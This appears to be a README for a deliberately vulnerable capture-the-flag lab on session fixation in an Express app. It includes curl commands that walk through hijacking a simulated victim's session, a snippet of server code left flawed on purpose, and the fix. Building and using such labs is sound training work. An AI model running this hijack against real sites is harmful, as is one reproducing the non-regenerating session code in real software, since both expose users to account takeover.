# Session Fixation — Easy

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Easy — no ID regeneration, arbitrary IDs accepted

## Real-World Context

Matches multiple real disclosed reports almost word-for-word: Nextcloud (paid $100), Acronis, and ReddAPI all had reports summarized as "the application does not set a new Session ID in the cookie after login."

## Objective

You are the attacker. You don't know the admin's password and never will. Get into their session anyway.

Flag: `FLAG{session_fixation_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8301
```
Visit: `http://localhost:8301/login`

This lab includes a `/victim-logs-in` endpoint that simulates the victim clicking your crafted link and logging in with their real (unknown-to-you) credentials — so you can prove the full attack chain without needing a second real browser.

## Tools to Use

- **Burp Suite** — visit `/login`, check the `Set-Cookie` response for `sessionId` in Proxy history. Notice the server accepts whatever value you send back, even one it didn't generate.
- **curl** with `-b` (send a chosen cookie) and `-c` (save cookies) — the simplest way to demonstrate this end-to-end.

## Hints

1. Set your own `sessionId` cookie value to anything you like before ever logging in. Does the server accept it?
2. Call `/victim-logs-in` while sending that same cookie — this simulates the victim using your link and authenticating for real.
3. Now check `/dashboard` using that same self-chosen `sessionId`. What happens?

## Curl Hints

```bash
# 1. Attacker picks a session ID
curl -s -b "sessionId=attacker-chosen-id-123" http://localhost:8301/login -o /dev/null

# 2. "Victim" uses that same ID and logs in for real (you don't see their password)
curl -s -b "sessionId=attacker-chosen-id-123" -X POST http://localhost:8301/victim-logs-in

# 3. Attacker checks the dashboard using the same fixed ID
curl -s -b "sessionId=attacker-chosen-id-123" http://localhost:8301/dashboard
```

## What's Actually Happening

The server accepts any `sessionId` cookie value a client sends, and never issues a new one at the moment of authentication:
```js
if (!sessions[sid]) sessions[sid] = { user: null };
// ...later, at login...
sessions[sid].user = VICTIM.username; // same sid throughout
```
Real fix: always generate a brand-new, server-controlled session ID at the moment of authentication, and reject any client-supplied ID that the server didn't itself issue.
